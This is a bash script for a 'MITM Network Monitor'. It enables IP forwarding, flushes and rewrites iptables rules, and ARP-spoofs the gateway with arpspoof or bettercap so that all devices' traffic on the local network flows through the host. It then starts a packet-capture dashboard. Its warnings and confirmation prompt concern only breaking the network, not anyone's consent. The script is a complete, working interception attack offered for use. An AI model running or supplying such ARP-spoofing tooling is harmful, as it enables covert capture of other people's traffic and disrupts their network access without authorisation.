#!/bin/bash
# ╔════════════════════════════════════════════════════════════════════════╗
# ║  ⚠️  DANGER: THIS SCRIPT CAN BREAK YOUR NETWORK CONNECTION ⚠️          ║
# ║                                                                        ║
# ║  This script uses ARP spoofing and flushes iptables rules.             ║
# ║  It WILL disrupt your WiFi/network and may require a system restart.   ║
# ║                                                                        ║
# ║  USE start_passive_monitor.sh INSTEAD for safe monitoring.             ║
# ╚════════════════════════════════════════════════════════════════════════╝
#
# MITM Network Monitor - Captures ALL traffic from ALL devices
# Uses arpspoof + iptables for proper forwarding

echo "╔════════════════════════════════════════════════════════════════╗"
echo "║  ⚠️  DANGER: MITM MODE - MAY BREAK YOUR CONNECTION ⚠️           ║"
echo "╚════════════════════════════════════════════════════════════════╝"
echo ""
echo "⚠️  WARNING: This script uses ARP spoofing and flushes iptables."
echo "⚠️  It can knock you offline and may require a restart to recover."
echo ""
read -p "Are you SURE you want to continue? (type 'yes' to proceed): " CONFIRM
if [ "$CONFIRM" != "yes" ]; then
    echo "Aborted. Use ./start_passive_monitor.sh for safe monitoring."
    exit 1
fi
echo ""

# Check if running as root
if [ "$EUID" -ne 0 ]; then 
    echo "❌ Must run with sudo"
    exit 1
fi

INTERFACE="${1:-wlan0}"
MY_IP=$(ip addr show $INTERFACE | grep 'inet ' | awk '{print $2}' | cut -d/ -f1)
GATEWAY=$(ip route | grep default | awk '{print $3}')

echo "🔧 Interface: $INTERFACE"
echo "🏠 Your IP: $MY_IP"
echo "🌐 Gateway: $GATEWAY"
echo ""

# Kill any existing processes
pkill -f arpspoof 2>/dev/null
pkill -f ettercap 2>/dev/null
pkill -f advanced_packet_monitor 2>/dev/null
sleep 1

# Enable IP forwarding
echo "📡 Enabling IP forwarding..."
echo 1 > /proc/sys/net/ipv4/ip_forward
sysctl -w net.ipv4.ip_forward=1 > /dev/null 2>&1

# Setup iptables for forwarding
echo "🔧 Setting up iptables..."
iptables -F
iptables -t nat -F
iptables -P FORWARD ACCEPT
iptables -A FORWARD -i $INTERFACE -j ACCEPT
iptables -A FORWARD -o $INTERFACE -j ACCEPT
iptables -t nat -A POSTROUTING -o $INTERFACE -j MASQUERADE

echo "✅ Forwarding enabled"
echo ""

# Start ARP spoofing in background
echo "🕵️  Starting ARP spoofing..."

# Spoof gateway to all hosts (tell everyone we are the gateway)
arpspoof -i $INTERFACE -t $GATEWAY -r $MY_IP > /tmp/arpspoof1.log 2>&1 &
SPOOF1_PID=$!

sleep 2

if ps -p $SPOOF1_PID > /dev/null 2>&1; then
    echo "✅ ARP spoofing active (PID: $SPOOF1_PID)"
else
    echo "⚠️  arpspoof failed, trying bettercap..."
    # Try bettercap as alternative
    if command -v bettercap &> /dev/null; then
        bettercap -iface $INTERFACE -eval "net.probe on; arp.spoof on; set arp.spoof.targets $GATEWAY" > /tmp/bettercap.log 2>&1 &
        SPOOF1_PID=$!
        sleep 2
        if ps -p $SPOOF1_PID > /dev/null 2>&1; then
            echo "✅ bettercap ARP spoofing active"
        else
            echo "⚠️  MITM failed - running in passive mode"
            SPOOF1_PID=""
        fi
    else
        echo "⚠️  No MITM tool available - running in passive mode"
        echo "   Install: sudo apt install dsniff (for arpspoof)"
        SPOOF1_PID=""
    fi
fi
echo ""

# Start the packet monitor
echo "🔍 Starting Packet Monitor..."
python3 advanced_packet_monitor.py -i $INTERFACE -p 9000 > /tmp/advanced_monitor.log 2>&1 &
MONITOR_PID=$!
sleep 3

if ps -p $MONITOR_PID > /dev/null; then
    echo "✅ Monitor running (PID: $MONITOR_PID)"
else
    echo "❌ Monitor failed to start"
    cat /tmp/advanced_monitor.log
    [ -n "$SPOOF1_PID" ] && kill $SPOOF1_PID 2>/dev/null
    exit 1
fi

echo ""
echo "╔════════════════════════════════════════════════════════════════╗"
echo "║                    🎉 READY 🎉                                 ║"
echo "╚════════════════════════════════════════════════════════════════╝"
echo ""
echo "📊 Dashboard: http://localhost:9000"
echo ""
echo "⚠️  Check if other devices still have internet!"
echo "   If not, press Ctrl+C immediately"
echo ""
echo "🛑 To stop: Ctrl+C"
echo ""

# Cleanup function
cleanup() {
    echo ""
    echo "🛑 Stopping..."
    [ -n "$SPOOF1_PID" ] && kill $SPOOF1_PID 2>/dev/null
    kill $MONITOR_PID 2>/dev/null
    
    # Restore iptables
    iptables -F
    iptables -t nat -F
    iptables -P FORWARD ACCEPT
    
    # Keep forwarding enabled briefly to restore connections
    sleep 2
    echo 0 > /proc/sys/net/ipv4/ip_forward
    
    echo "✅ Stopped - network restored"
    exit 0
}

trap cleanup SIGINT SIGTERM

# Monitor the log
tail -f /tmp/advanced_monitor.log
